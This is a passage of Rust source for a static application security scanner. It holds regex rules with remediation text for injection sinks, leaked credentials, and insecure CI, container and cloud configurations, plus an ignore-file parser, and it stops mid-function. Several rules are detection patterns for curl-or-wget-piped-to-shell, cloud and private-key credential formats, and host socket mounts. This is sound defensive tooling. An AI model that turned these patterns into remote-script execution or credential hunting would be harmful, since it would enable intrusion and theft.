// Copyright (c) 2026 Eric Jang (eric@dealign.ai) — https://abliterated.tools · https://dealign.ai · @dealignai
// Proprietary — All Rights Reserved. See LICENSE for terms.

use abliterated_platform::{is_path_in_protected_dirs, protected_credential_dirs};
use ignore::WalkBuilder;
use regex::Regex;
use serde::{Deserialize, Serialize};
use std::fs;
use std::path::Path;
use std::sync::OnceLock;

const MAX_SAST_FILES: usize = 5_000;

static COMPILED_RULES: OnceLock<Vec<(&'static StaticRule, Regex)>> = OnceLock::new();
static ADD_VERIFIED_CHECKSUM_RE: OnceLock<Regex> = OnceLock::new();

fn has_verified_add_checksum(line: &str) -> bool {
    let re = ADD_VERIFIED_CHECKSUM_RE.get_or_init(|| {
        Regex::new(r"(?i)--checksum=(?:sha256:[0-9a-f]{64}|sha512:[0-9a-f]{128})(?:\s|$)")
            .expect("valid checksum regex")
    });
    re.is_match(line)
}

pub(crate) fn is_standalone_comment_line(line: &str) -> bool {
    let t = line.trim_start();
    t.starts_with('#')
        || t.starts_with("//")
        || t.starts_with("/*")
        || t.starts_with("--")
        || t.starts_with("<!--")
}

fn compiled_rules() -> &'static [(&'static StaticRule, Regex)] {
    COMPILED_RULES.get_or_init(|| {
        BUILTIN_RULES
            .iter()
            .filter_map(|r| Regex::new(r.pattern).ok().map(|re| (r, re)))
            .collect()
    })
}

#[derive(Debug, Clone, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct SastDiagnostic {
    pub id: String,
    pub rule_id: String,
    #[serde(default)]
    pub cwe: String,
    pub title: String,
    pub severity: String, // "critical" | "high" | "medium" | "low" | "info"
    pub file_path: String,
    pub relative_path: String,
    pub line_number: usize,
    #[serde(default)]
    pub column: usize,
    #[serde(default)]
    pub snippet: String,
    #[serde(default)]
    pub remediation: String,
    pub scanner: String,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum RuleFileScope {
    All,
    GithubWorkflow,
    ContainerFile,
    YamlManifest,
    CiContainerOrShell,
    TerraformOrHcl,
}

fn is_container_basename(lower_base: &str) -> bool {
    lower_base == "dockerfile"
        || lower_base.starts_with("dockerfile.")
        || lower_base.ends_with(".dockerfile")
        || lower_base == "containerfile"
        || lower_base.starts_with("containerfile.")
        || lower_base.ends_with(".containerfile")
}

fn rule_matches_path(scope: RuleFileScope, relative: &str) -> bool {
    if scope == RuleFileScope::All {
        return true;
    }
    let norm = relative.replace('\\', "/").to_ascii_lowercase();
    let base = norm.rsplit('/').next().unwrap_or(norm.as_str());
    let is_yaml = base.ends_with(".yml") || base.ends_with(".yaml");
    let is_gh_workflow =
        is_yaml && (norm.starts_with(".github/workflows/") || norm.contains("/.github/workflows/"));
    let is_container = is_container_basename(base);
    let is_shell = base.ends_with(".sh")
        || base.ends_with(".bash")
        || base.ends_with(".zsh")
        || base == "makefile"
        || base.starts_with("makefile.");
    let is_terraform_hcl =
        base.ends_with(".tf") || base.ends_with(".tfvars") || base.ends_with(".hcl");
    match scope {
        RuleFileScope::All => true,
        RuleFileScope::GithubWorkflow => is_gh_workflow,
        RuleFileScope::ContainerFile => is_container,
        RuleFileScope::YamlManifest => is_yaml,
        RuleFileScope::CiContainerOrShell => is_yaml || is_container || is_shell,
        RuleFileScope::TerraformOrHcl => is_terraform_hcl,
    }
}

fn open_regular_nonblocking(path: &Path) -> Option<fs::File> {
    let mut opts = fs::OpenOptions::new();
    opts.read(true);
    #[cfg(unix)]
    {
        use std::os::unix::fs::OpenOptionsExt;
        // Prevent hanging on Unix FIFOs/named pipes and refuse symlink swap TOCTOU.
        opts.custom_flags(libc::O_NONBLOCK | libc::O_NOFOLLOW);
    }
    opts.open(path).ok()
}

struct StaticRule {
    rule_id: &'static str,
    cwe: &'static str,
    title: &'static str,
    severity: &'static str,
    pattern: &'static str,
    remediation: &'static str,
    file_scope: RuleFileScope,
}

const BUILTIN_RULES: &[StaticRule] = &[
    StaticRule {
        rule_id: "SEC-001",
        cwe: "CWE-798",
        title: "Potential Hardcoded API Key or Secret Literal",
        severity: "critical",
        pattern: r#"(?i)(api[_-]?key|secret[_-]?key|private[_-]?key|bearer)\s*[:=]\s*["'][A-Za-z0-9_\-]{18,}["']"#,
        remediation: "Move credentials into OS Keychain or an ignored environment file; rotate exposed keys.",
        file_scope: RuleFileScope::All,
    },
    StaticRule {
        rule_id: "SEC-002",
        cwe: "CWE-295",
        title: "Disabled TLS Certificate Verification",
        severity: "high",
        pattern: r"(rejectUnauthorized\s*:\s*false|danger_accept_invalid_certs\s*\(\s*true\s*\)|verify\s*=\s*False)",
        remediation: "Re-enable strict TLS certificate verification outside isolated local lab harnesses.",
        file_scope: RuleFileScope::All,
    },
    StaticRule {
        rule_id: "SEC-003",
        cwe: "CWE-347",
        title: "Unpinned JWT Algorithm or Verification Bypass",
        severity: "high",
        pattern: r#"(?i)(algorithms\s*:\s*\[\s*["']none["']|verify_signature["']?\s*:\s*false)"#,
        remediation: "Pin an explicit asymmetric or HMAC algorithm allowlist during token verification.",
        file_scope: RuleFileScope::All,
    },
    StaticRule {
        rule_id: "SEC-004",
        cwe: "CWE-95",
        title: "Dynamic Code Evaluation Sink",
        severity: "high",
        pattern: r"\b(eval\s*\(|new\s+Function\s*\()",
        remediation: "Replace dynamic evaluation with structured parsers or explicit dispatch maps.",
        file_scope: RuleFileScope::All,
    },
    StaticRule {
        rule_id: "SEC-005",
        cwe: "CWE-79",
        title: "Raw HTML Injection Sink",
        severity: "medium",
        pattern: r"(dangerouslySetInnerHTML|innerHTML\s*=)",
        remediation: "Render escaped text nodes or sanitize HTML through a strict allowlist sanitizer.",
        file_scope: RuleFileScope::All,
    },
    StaticRule {
        rule_id: "SEC-006",
        cwe: "CWE-942",
        title: "Permissive Wildcard CORS Header",
        severity: "medium",
        pattern: r#"Access-Control-Allow-Origin["']?\s*[:,]\s*["']\*["']"#,
        remediation: "Restrict CORS origins to an explicit allowlist, especially on authenticated APIs.",
        file_scope: RuleFileScope::All,
    },
    StaticRule {
        rule_id: "SEC-007",
        cwe: "CWE-798",
        title: "Hardcoded Cloud, VCS, or Private Key Credential",
        severity: "critical",
        pattern: r"(AKIA[0-9A-Z]{16}|ghp_[A-Za-z0-9]{36}|sk_live_[A-Za-z0-9]{20,}|xox[baprs]-[A-Za-z0-9-]{16,}|-----BEGIN (RSA|EC|OPENSSH|PGP) PRIVATE KEY-----)",
        remediation: "Immediately revoke and rotate the leaked credential and remove it from source control.",
        file_scope: RuleFileScope::All,
    },
    StaticRule {
        rule_id: "SEC-008",
        cwe: "CWE-89",
        title: "Potential SQL Injection via String Interpolation",
        severity: "critical",
        pattern: r#"(?i)(SELECT|INSERT|UPDATE|DELETE)\b[^\n]{0,80}(\$\{[^}]+\}|"\s*\+\s*[A-Za-z_]|'\s*\+\s*[A-Za-z_]|%\s*\()"#,
        remediation: "Use parameterized queries / prepared statements instead of string concatenation or interpolation.",
        file_scope: RuleFileScope::All,
    },
    StaticRule {
        rule_id: "SEC-009",
        cwe: "CWE-78",
        title: "OS Command Injection Sink",
        severity: "critical",
        pattern: r"(subprocess\.[A-Za-z_]+\([^\n]*shell\s*=\s*True|os\.system\s*\(|child_process\.exec\s*\()",
        remediation: "Invoke executables directly with an argument array (`shell: false`) and validate untrusted inputs.",
        file_scope: RuleFileScope::All,
    },
    StaticRule {
        rule_id: "SEC-010",
        cwe: "CWE-502",
        title: "Unsafe Deserialization Sink",
        severity: "high",
        pattern: r"\b(pickle\.loads?\s*\(|yaml\.load\s*\(|marshal\.loads?\s*\(|unserialize\s*\()",
        remediation: "Use safe serializers such as JSON or `yaml.safe_load` and never deserialize untrusted binary blobs.",
        file_scope: RuleFileScope::All,
    },
    StaticRule {
        rule_id: "SEC-011",
        cwe: "CWE-327",
        title: "Weak Cryptographic Hash or Legacy Cipher",
        severity: "medium",
        pattern: r#"(?i)(createHash\s*\(\s*["'](md5|sha1)["']\)|hashlib\.(md5|sha1)\s*\(|DESede|AES/ECB)"#,
        remediation: "Use SHA-256/SHA-3 for integrity, Argon2/bcrypt for passwords, and AEAD ciphers (AES-GCM/ChaCha20-Poly1305).",
        file_scope: RuleFileScope::All,
    },
    StaticRule {
        rule_id: "SEC-012",
        cwe: "CWE-338",
        title: "Insecure PRNG Used for Security Token or Nonce",
        severity: "medium",
        pattern: r"(?i)(token|secret|nonce|session|key|otp)[^\n]{0,40}Math\.random\s*\(",
        remediation: "Use cryptographically secure randomness (`crypto.randomBytes`, `getrandom`, or `secrets.token_urlsafe`).",
        file_scope: RuleFileScope::All,
    },
    StaticRule {
        rule_id: "SEC-013",
        cwe: "CWE-1321",
        title: "Potential Prototype Pollution Vector",
        severity: "high",
        pattern: r#"(Object\.assign\s*\([^\n]*__proto__|\[[^\],\n]{0,24}["']__proto__["']\]\s*=|constructor\s*\.\s*prototype\s*[=\[])"#,
        remediation: "Reject `__proto__`, `constructor`, and `prototype` keys or use `Object.create(null)` / `Map`.",
        file_scope: RuleFileScope::All,
    },
    StaticRule {
        rule_id: "SEC-014",
        cwe: "CWE-918",
        title: "Potential SSRF via User-Controlled Request URL",
        severity: "high",
        pattern: r"\b(fetch|axios\.(get|post|request)|requests\.(get|post))\s*\(\s*(req\.(query|body|params)|request\.(args|form|json))",
        remediation: "Validate destination schemes, pin allowlisted hostnames, and block loopback/private/link-local IP ranges.",
        file_scope: RuleFileScope::All,
    },
    StaticRule {
        rule_id: "SEC-015",
        cwe: "CWE-601",
        title: "Potential Open Redirect from Unvalidated Parameter",
        severity: "medium",
        pattern: r"\b(res\.redirect|redirect)\s*\(\s*(req\.(query|body|params)|request\.(args|form))",
        remediation: "Validate redirect targets against an allowlist of relative paths or trusted origins.",
        file_scope: RuleFileScope::All,
    },
    StaticRule {
        rule_id: "SEC-016",
        cwe: "CWE-22",
        title: "Potential Path Traversal in File Operation",
        severity: "high",
        pattern: r"\b(readFileSync|readFile|writeFileSync|sendFile|open)\s*\(\s*(req\.(query|body|params)|request\.(args|form))",
        remediation: "Canonicalize paths and assert the resolved path starts with an intended base directory.",
        file_scope: RuleFileScope::All,
    },
    StaticRule {
        rule_id: "SEC-017",
        cwe: "CWE-489",
        title: "Debug Mode Enabled in Application Config",
        severity: "low",
        pattern: r"\b(DEBUG\s*=\s*True|app\.run\s*\([^\n]*debug\s*=\s*True)",
        remediation: "Disable debug mode and interactive tracebacks in staging/production builds.",
        file_scope: RuleFileScope::All,
    },
    StaticRule {
        rule_id: "SEC-018",
        cwe: "CWE-200",
        title: "GraphQL Introspection Explicitly Enabled",
        severity: "low",
        pattern: r"\bintrospection\s*:\s*true\b",
        remediation: "Disable GraphQL introspection in production unless schema discovery is intentionally public.",
        file_scope: RuleFileScope::All,
    },
    StaticRule {
        rule_id: "SEC-019",
        cwe: "CWE-614",
        title: "Session Cookie Missing HttpOnly or Secure Flag",
        severity: "medium",
        pattern: r"\b(httpOnly\s*:\s*false|secure\s*:\s*false)\b",
        remediation: "Set `httpOnly: true`, `secure: true`, and `sameSite: 'lax'` or `'strict'` on session cookies.",
        file_scope: RuleFileScope::All,
    },
    StaticRule {
        rule_id: "SEC-020",
        cwe: "CWE-208",
        title: "Potential Timing-Unsafe Secret or HMAC Comparison",
        severity: "medium",
        pattern: r"(?i)(signature|hmac|digest|api_?key|webhook_?secret)\s*(===|==|!==|!=)\s*[A-Za-z_]",
        remediation: "Use constant-time comparison (`crypto.timingSafeEqual`, `hmac.compare_digest`, or `subtle::ConstantTimeEq`).",
        file_scope: RuleFileScope::All,
    },
    StaticRule {
        rule_id: "SEC-021",
        cwe: "CWE-1336",
        title: "Potential Server-Side Template Injection (SSTI)",
        severity: "high",
        pattern: r"\b(render_template_string\s*\(|(ejs|pug|nunjucks)\.render\s*\(\s*(req\.(query|body|params)|request\.(args|form)))",
        remediation: "Render static template files with structured context parameters instead of interpolating untrusted template strings.",
        file_scope: RuleFileScope::All,
    },
    StaticRule {
        rule_id: "SEC-022",
        cwe: "CWE-611",
        title: "XML External Entity (XXE) Resolution Enabled",
        severity: "high",
        pattern: r"(resolve_entities\s*=\s*True|noent\s*:\s*true|external-general-entities[^\n]{0,30}true)",
        remediation: "Disable external entity resolution and DTD processing in XML parsers (e.g., defusedxml or `resolve_entities=False`).",
        file_scope: RuleFileScope::All,
    },
    StaticRule {
        rule_id: "SEC-023",
        cwe: "CWE-377",
        title: "Insecure Predictable Temporary File Creation",
        severity: "medium",
        pattern: r"\b(tempfile\.mktemp\s*\(|os\.tmpnam\s*\()",
        remediation: "Use atomic exclusive temp file APIs such as `tempfile.NamedTemporaryFile` or `mkstemp`.",
        file_scope: RuleFileScope::All,
    },
    StaticRule {
        rule_id: "SEC-024",
        cwe: "CWE-1333",
        title: "Dynamic RegExp Constructed from Request Input (ReDoS Risk)",
        severity: "high",
        pattern: r"\bnew\s+RegExp\s*\(\s*(req\.(query|body|params)|request\.(args|form))",
        remediation: "Escape untrusted regex metacharacters or use literal substring matching with length bounds.",
        file_scope: RuleFileScope::All,
    },
    StaticRule {
        rule_id: "SEC-025",
        cwe: "CWE-915",
        title: "Potential Mass Assignment from Unfiltered Request Body",
        severity: "high",
        pattern: r"\.(create|update|findOneAndUpdate|insertMany)\s*\(\s*(req\.body|request\.(json|form))\s*\)",
        remediation: "Explicitly allowlist permitted fields with a schema validator (Zod/Pydantic/DTO) before persisting.",
        file_scope: RuleFileScope::All,
    },
    StaticRule {
        rule_id: "SEC-026",
        cwe: "CWE-798",
        title: "Hardcoded Fallback Secret in Environment Lookup",
        severity: "high",
        pattern: r#"(?i)(jwt|session|auth|signing|cookie)[A-Z0-9_]*SECRET[A-Z0-9_]*\s*(\|\||\?\?)\s*["'][^"']{3,}["']"#,
        remediation: "Fail fast on startup when required signing secrets are absent instead of falling back to a hardcoded literal.",
        file_scope: RuleFileScope::All,
    },
    // Defensive CI/CD & Container Supply-Chain Rules (file-type scoped to prevent source-code noise)
    StaticRule {
        rule_id: "SEC-027",
        cwe: "CWE-78",
        title: "GitHub Actions Untrusted Event Expression Interpolation",
        severity: "high",
        pattern: r"\$\{\{\s*github\.event\.(issue\.(title|body)|pull_request\.(title|body|head\.(ref|label))|comment\.body|review\.body|discussion\.(title|body)|head_commit\.message|workflow_run\.head_branch)\s*\}\}",
        remediation: "Bind untrusted GitHub event fields to an intermediate `env:` variable and quote it inside shell steps instead of interpolating `${{ github.event.* }}` directly.",
        file_scope: RuleFileScope::GithubWorkflow,
    },
    StaticRule {
        rule_id: "SEC-028",
        cwe: "CWE-829",
        title: "Unpinned GitHub Action Mutable Branch Reference",
        severity: "medium",
        pattern: r#"(?i)^\s*-?\s*uses\s*:\s*["']?[A-Za-z0-9_.-]+/[A-Za-z0-9_.-]+(?:/[A-Za-z0-9_./-]+)?@(main|master|head|latest)(?:\b|["'])"#,
        remediation: "Pin third-party GitHub Actions to an immutable full 40-character commit SHA (with a version comment) instead of a mutable branch ref.",
        file_scope: RuleFileScope::GithubWorkflow,
    },
    StaticRule {
        rule_id: "SEC-029",
        cwe: "CWE-732",
        title: "Overly Broad GitHub Actions `write-all` Permissions",
        severity: "high",
        pattern: r"(?i)^\s*permissions\s*:\s*write-all\b",
        remediation: "Replace `permissions: write-all` with least-privilege explicit permissions (for example, `contents: read`).",
        file_scope: RuleFileScope::GithubWorkflow,
    },
    StaticRule {
        rule_id: "SEC-030",
        cwe: "CWE-250",
        title: "Container Configured to Run as Root User",
        severity: "medium",
        pattern: r"(?i)^\s*USER\s+(root|0)(?:\s*:\s*(root|0))?\s*(?:#.*)?$",
        remediation: "Drop privileges with a dedicated non-root `USER` (for example, `USER 10001:10001`) before the container entrypoint.",
        file_scope: RuleFileScope::ContainerFile,
    },
    StaticRule {
        rule_id: "SEC-031",
        cwe: "CWE-250",
        title: "Privileged Container Execution Enabled",
        severity: "high",
        pattern: r"(?i)^\s*privileged\s*:\s*true\b",
        remediation: "Remove `privileged: true` and grant only the minimum required Linux capabilities (`cap_add`) with `allowPrivilegeEscalation: false`.",
        file_scope: RuleFileScope::YamlManifest,
    },
    StaticRule {
        rule_id: "SEC-032",
        cwe: "CWE-829",
        title: "Unverified Remote Script Piped Directly to Shell",
        severity: "high",
        pattern: r"(?i)\b(curl|wget)\b[^\n|]{1,180}\|\s*(sudo\s+)?(ba|z|da|a)?sh\b",
        remediation: "Download installer artifacts to a local file, verify cryptographic SHA-256 checksums or signatures, and inspect before executing.",
        file_scope: RuleFileScope::CiContainerOrShell,
    },
    StaticRule {
        rule_id: "SEC-033",
        cwe: "CWE-732",
        title: "World-Writable File Permission (`chmod 777` / `a+rwx`)",
        severity: "medium",
        pattern: r"(?i)\bchmod\s+(?:-[A-Za-z]+\s+)*(?:0?777|a\+rwx)\b",
        remediation: "Apply least-privilege permissions (such as `0644`/`0755` or `0600` for secrets) instead of world-writable `777`.",
        file_scope: RuleFileScope::CiContainerOrShell,
    },
    StaticRule {
        rule_id: "SEC-038",
        cwe: "CWE-250",
        title: "Container Shares Host Namespace (`hostPID` / `hostIPC` / `hostNetwork`)",
        severity: "high",
        pattern: r#"(?i)^\s*(?:hostPID|hostIPC|hostNetwork)\s*:\s*true\b|^\s*(?:network_mode|pid|ipc)\s*:\s*["']?host["']?\s*(?:#.*)?$"#,
        remediation: "Keep pods and services isolated in dedicated namespaces; remove `hostPID`/`hostIPC`/`hostNetwork: true` and `network_mode: host`.",
        file_scope: RuleFileScope::YamlManifest,
    },
    StaticRule {
        rule_id: "SEC-039",
        cwe: "CWE-250",
        title: "Container Mounts Host Runtime Socket or Sensitive Root Filesystem",
        severity: "high",
        pattern: r#"(?i)(?:^|\s|["'-])(?:/var/run/docker\.sock|/run/containerd/containerd\.sock|/var/run/crio/crio\.sock)\b|^\s*-\s*["']?/(?:etc|root|proc|sys)?\s*:[^:\s]"#,
        remediation: "Avoid exposing host container runtime sockets (`docker.sock`/`containerd.sock`) or mounting `/`, `/etc`, `/root`, `/proc`, or `/sys` into containers.",
        file_scope: RuleFileScope::YamlManifest,
    },
    StaticRule {
        rule_id: "SEC-040",
        cwe: "CWE-250",
        title: "Container Privilege Escalation or Dangerous Linux Capability Enabled",
        severity: "high",
        pattern: r#"(?i)^\s*allowPrivilegeEscalation\s*:\s*true\b|^\s*(?:add|cap_add)\s*:\s*\[[^\]]*\b(?:SYS_ADMIN|SYS_PTRACE|ALL)\b|^\s*-\s*["']?(?:SYS_ADMIN|SYS_PTRACE)["']?\s*(?:#.*)?$"#,
        remediation: "Set `allowPrivilegeEscalation: false`, drop `ALL` Linux capabilities, and avoid granting `SYS_ADMIN`, `SYS_PTRACE`, or `ALL`.",
        file_scope: RuleFileScope::YamlManifest,
    },
    StaticRule {
        rule_id: "SEC-041",
        cwe: "CWE-829",
        title: "Mutable `:latest` Base Image or Unverified `ADD http(s)://` in Containerfile",
        severity: "medium",
        pattern: r"(?i)^\s*FROM\s+(?:--platform=\S+\s+)?[^\s@#]+:latest(?:\s+AS\s+\S+)?\s*(?:#.*)?$|^\s*ADD\s+(?:--\S+\s+)*https?://",
        remediation: "Pin container base images to an explicit version tag + `@sha256:` digest, and replace `ADD http(s)://` with checksum-verified downloads.",
        file_scope: RuleFileScope::ContainerFile,
    },
    StaticRule {
        rule_id: "SEC-042",
        cwe: "CWE-284",
        title: "Public Cloud Storage/Database Exposure or Disabled Encryption in IaC",
        severity: "high",
        pattern: r#"(?i)^\s*(?:acl\s*=\s*["']public-read(?:-write)?["']|publicly_accessible\s*=\s*true\b|(?:block_public_acls|block_public_policy|ignore_public_acls|restrict_public_buckets|storage_encrypted)\s*=\s*false\b)"#,
        remediation: "Keep cloud buckets/databases private (`publicly_accessible = false`, public-access blocks enabled) and enforce encryption at rest (`storage_encrypted = true`).",
        file_scope: RuleFileScope::TerraformOrHcl,
    },
];

/// Runs a fast, zero-dependency static security sweep across the workspace (42 OWASP/API/CI-CD/Container/IaC/Supply-Chain rules).
/// Findings map 1:1 to Monaco Editor inline squiggles, Problems drawer rows, and SARIF 2.1.0 exports.
pub struct IgnoreRule {
    rule_id: Option<String>, // None means suppress all rules
    path_prefix: Option<String>, // None means suppress across all paths
}

/// Public helper so Web3 & SARIF scanners share the exact `.abliteratedignore` parser with SAST.
pub fn load_workspace_ignore_rules(root: &Path) -> Vec<IgnoreRule> {
    load_abliterated_ignore(root)
}

/// Public helper checking whether `(rule_id, relative_path)` is suppressed by `.abliteratedignore`.
pub fn is_rule_ignored_for_path(ignore_rules: &[IgnoreRule], rule_id: &str, relative_path: &str) -> bool {
    is_suppressed_by_ignore(ignore_rules, rule_id, relative_path)
}

fn load_abliterated_ignore(root: &Path) -> Vec<IgnoreRule> {
    use std::io::Read;
    let candidate = root.join(".abliteratedignore");
    let Ok(meta) = fs::symlink_metadata(&candidate) else {
        return Vec::new();
    };
    if meta.file_type().is_symlink() || !meta.is_file() {
        return Vec::new();
    }
    let Some(file) = open_regular_nonblocking(&candidate) else {
        return Vec::new();
    };
    let Ok(open_meta) = file.metadata() else {
        return Vec::new();
    };
    if !open_meta.is_file() {
        return Vec::new();
    }
    #[cfg(unix)]
    {
        use std::os::unix::fs::MetadataExt;
        if meta.dev() != open_meta.dev() || meta.ino() != open_meta.ino() {
            return Vec::new();
        }
    }
    let mut buf = Vec::new();
    if file.take(32 * 1024).read_to_end(&mut buf).is_err() {
        return Vec::new();
    }
    let text = String::from_utf8_lossy(&buf);
    load_abliterated_ignore_lines(&text)
}

fn is_standalone_sast_rule_id(raw: &str) -> bool {
    let trimmed = raw.trim();
    let bytes = trimmed.as_bytes();
    if bytes.len() > 4
        && bytes[..4].eq_ignore_ascii_case(b"SEC-")
        && bytes[4..].iter().all(u8::is_ascii_digit)
    {
        return true;
    }
    if bytes.len() > 5
        && bytes[..5].eq_ignore_ascii_case(b"WEB3-")
        && bytes[5..]
            .iter()
            .all(|b| b.is_ascii_alphanumeric() || *b == b'-')
    {
        return true;
    }
    if bytes.len() > 4
        && bytes[..4].eq_ignore_ascii_case(b"CWE-")
        && bytes[4..].iter().all(u8::is_ascii_digit)
    {
        return true;
    }
    false
}

/// Accepts `SEC-NNN`, `WEB3-*`, and safe Semgrep/CodeQL/Trivy/SARIF rule IDs on the left side of
/// `<rule_id>:<path>` entries while rejecting path traversal, whitespace, or control chars.
fn is_valid_sast_rule_id(raw: &str) -> bool {
    let trimmed = raw.trim();
    if is_standalone_sast_rule_id(trimmed) {
        return true;
    }
    let bytes = trimmed.as_bytes();
    if bytes.len() < 2 || bytes.len() > 96 {
        return false;
    }
    if !bytes[0].is_ascii_alphabetic() {
        return false;
    }
    // Reject obvious Windows drive letters or bare dots; require at least one digit/dash/dot/underscore
    let has_rule_marker = bytes
        .iter()
        .any(|b| b.is_ascii_digit() || matches!(*b, b'-' | b'.' | b'_'));
    has_rule_marker
        && !trimmed.contains("..")
        && bytes
            .iter()
            .all(|b| b.is_ascii_alphanumeric() || matches!(*b, b'-' | b'_' | b'.'))
}

fn normalize_ignore_path(raw: &str, allow_leading_slash: bool) -> Result<Option<String>, &'static str> {
    let p = raw.trim().replace('\\', "/");
    if (!allow_leading_slash && p.starts_with('/'))
        || (p.len() >= 2 && p.as_bytes()[0].is_ascii_alphabetic() && p.as_bytes()[1] == b':')
    {
        return Err("Ignore path cannot be absolute or drive-prefixed");
    }
    if p.split('/').any(|seg| seg == "..") {
        return Err("Ignore path cannot contain '..' traversal");
    }
    let mut stripped = p.as_str();
    loop {
        if let Some(rest) = stripped.strip_prefix("./") {
            stripped = rest;
        } else if allow_leading_slash && stripped.starts_with('/') {
            stripped = stripped.trim_start_matches('/');
        } else {
            break;
        }
    }
    let core = stripped.trim_end_matches('/');
    if core.is_empty() || core == "." || core == "*" {
        return Ok(None);
    }
    Ok(Some(stripped.to_string()))
}

fn parse_abliterated_ignore_entry(
    raw_line: &str,
    allow_leading_slash: bool,
) -> Result<Option<IgnoreRule>, &'static str> {
    let line = raw_line.trim();
    if line.is_empty() || line.starts_with('#') {
        return Ok(None);
    }
    if line.chars().any(char::is_control) || line.contains('#') {
        return Err("Invalid .abliteratedignore entry (control chars or inline '#' rejected)");
    }
    if (!allow_leading_slash && (line.starts_with('/') || line.starts_with('\\')))
        || (line.len() >= 2 && line.as_bytes()[0].is_ascii_alphabetic() && line.as_bytes()[1] == b':')
    {
        return Err("Ignore path cannot be absolute or drive-prefixed");
    }
    if let Some((left, right)) = line.split_once(':') {
        let rule_part = left.trim();
        let rule_id = if rule_part == "*" || rule_part.eq_ignore_ascii_case("all") {
            None
        } else if is_valid_sast_rule_id(rule_part) {
            Some(rule_part.to_ascii_uppercase())
        } else {
            return Err("Invalid rule ID (expected SEC-NNN, WEB3-*, SARIF rule ID, '*', or 'all')");
        };
        let path_prefix = normalize_ignore_path(right, allow_leading_slash)?;
        if rule_id.is_none() && path_prefix.is_none() {
            return Err("Refusing global wildcard SAST suppression entry");
        }
        return Ok(Some(IgnoreRule {
            rule_id,
            path_prefix,
        }));
    }
    if is_standalone_sast_rule_id(line) {
        return Ok(Some(IgnoreRule {
            rule_id: Some(line.to_ascii_uppercase()),
            path_prefix: None,
        }));
    }
    if line == "*" || line.eq_ignore_ascii_case("all") {
        return Err("Refusing global wildcard SAST suppression entry");
    }
    let Some(path_prefix) = normalize_ignore_path(line, allow_leading_slash)? else {
        return Err("Refusing root or wildcard-only SAST suppression entry");
    };
    Ok(Some(IgnoreRule {
        rule_id: None,
        path_prefix: Some(path_prefix),
    }))
}

fn load_abliterated_ignore_lines(text: &str) -> Vec<IgnoreRule> {
    let mut rules = Vec::new();
    for raw_line in text.lines() {
        if let Ok(Some(rule)) = parse_abliterated_ignore_entry(raw_line, true) {
            rules.push(rule);
        }
    }
    rules
}

pub(crate) fn is_suppressed_by_ignore(ignore_rules: &[IgnoreRule], rule_id: &str, relative_path: &str) -> bool {
    let norm_rel = relative_path.replace('\\', "/");
    for ir in ignore_rules {
        if let Some(ref target_rule) = ir.rule_id {
            if !target_rule.eq_ignore_ascii_case(rule_id) {
                continue;
            }
        }
        match &ir.path_prefix {
            None => return true,
            Some(prefix) => {
                let trimmed = prefix.trim_end_matches('/');
                if norm_rel == trimmed
                    || norm_rel.starts_with(&format!("{trimmed}/"))
                    || (prefix.ends_with('/') && norm_rel.starts_with(prefix))
                {
                    return true;
                }
            }
        }
    }
    false
}

pub fn is_suppressed_inline(line: &str, rule_id: &str) -> bool {
    let lower = line.to_ascii_lowercase();
    let Some(pos) = lower.find("abliterated-ignore:") else {
        return false;
    };
    let rest = &lower[pos + "abliterated-ignore:".len()..];
    let target = rule_id.to_ascii_lowercase();

    // Parse only the immediate comma/whitespace-separated rule-ID list following `abliterated-ignore:`,
    // stopping before any justification prose (e.g. `SEC-014 — needed for all endpoints`) so prose "all"
    // never silently suppresses unrelated security rules.
    let mut saw_any_rule_token = false;
    for raw_tok in rest.split(|c: char| c.is_ascii_whitespace() || c == ',') {
        let tok = raw_tok
            .trim_end_matches([';', ')'])
            .trim_end_matches("-->")
            .trim_end_matches("*/")
            .trim_end_matches([';', '*', ')', ',']);
        if tok.is_empty() {
            continue;
        }
        if tok == "all" {
            return !saw_any_rule_token;
        }
        let is_rule_id = is_valid_sast_rule_id(tok)
            && (tok.starts_with("sec-")
                || tok.starts_with("web3-")
                || tok.starts_with("cwe-")
                || tok.contains('-')
                || tok.contains('.'));
        if !is_rule_id {
            break;
        }
        saw_any_rule_token = true;
        if tok == target {
            return true;
        }
    }
    false
}

/// Filters an arbitrary list of SAST, Web3, or imported SARIF diagnostics against the workspace's
/// `.abliteratedignore` rules using the exact same matching semantics as built-in SAST scanning.
pub fn filter_diagnostics_by_ignore(
    root_path: &str,
    diagnostics: Vec<SastDiagnostic>,
) -> Vec<SastDiagnostic> {
    let trimmed = root_path.trim();
    if trimmed.is_empty() || diagnostics.is_empty() {
        return diagnostics;
    }
    let root = Path::new(trimmed);
    let ignore_rules = load_workspace_ignore_rules(root);
    if ignore_rules.is_empty() {
        return diagnostics;
    }
    diagnostics
        .into_iter()
        .filter(|d| {
            !is_suppressed_by_ignore(&ignore_rules, &d.rule_id, &d.relative_path)
                && (d.cwe.trim().is_empty()
                    || !is_suppressed_by_ignore(&ignore_rules, &d.cwe, &d.relative_path))
        })
        .collect()
}

pub const MAX_IGNORE_FILE_BYTES: usize = 32 * 1024;

/// Safely appends a single rule or path suppression entry to `<root_path>/.abliteratedignore`.
/// Enforces symlink refusal, Unix dev/ino TOCTOU validation, protected-path checks,
/// single-line sanitization, deduplication, and 32 KiB file size cap.
pub fn append_sast_ignore_rule(root_path: &str, entry: &str) -> Result<String, String> {
    use std::io::Read;
    let trimmed_root = root_path.trim();
    if trimmed_root.is_empty() {
        return Err("Workspace root cannot be empty".into());
    }
    let canon_root = fs::canonicalize(trimmed_root)
        .map_err(|e| format!("Invalid workspace root '{trimmed_root}': {e}"))?;
    let protected = protected_credential_dirs();
    if is_path_in_protected_dirs(&canon_root, &protected) {
        return Err("Refusing to modify .abliteratedignore inside protected credential directory".into());
    }

    let clean_entry = entry.trim();
    if clean_entry.is_empty()
        || clean_entry.len() > 256
        || clean_entry.starts_with('#')
    {
        return Err("Invalid .abliteratedignore entry".into());
    }
    match parse_abliterated_ignore_entry(clean_entry, false) {
        Ok(Some(_)) => {}
        Ok(None) => return Err("Invalid .abliteratedignore entry".into()),
        Err(msg) => return Err(msg.to_string()),
    }

    let candidate = canon_root.join(".abliteratedignore");
    let existing = match fs::symlink_metadata(&candidate) {
        Ok(meta) => {
            if meta.file_type().is_symlink() || !meta.is_file() {
                return Err("Refusing symlink or non-regular .abliteratedignore".into());
            }
            let mut open_opts = fs::OpenOptions::new();
            open_opts.read(true);
            #[cfg(unix)]
            {
                use std::os::unix::fs::OpenOptionsExt;
                open_opts.custom_flags(libc::O_NONBLOCK | libc::O_NOFOLLOW);
            }
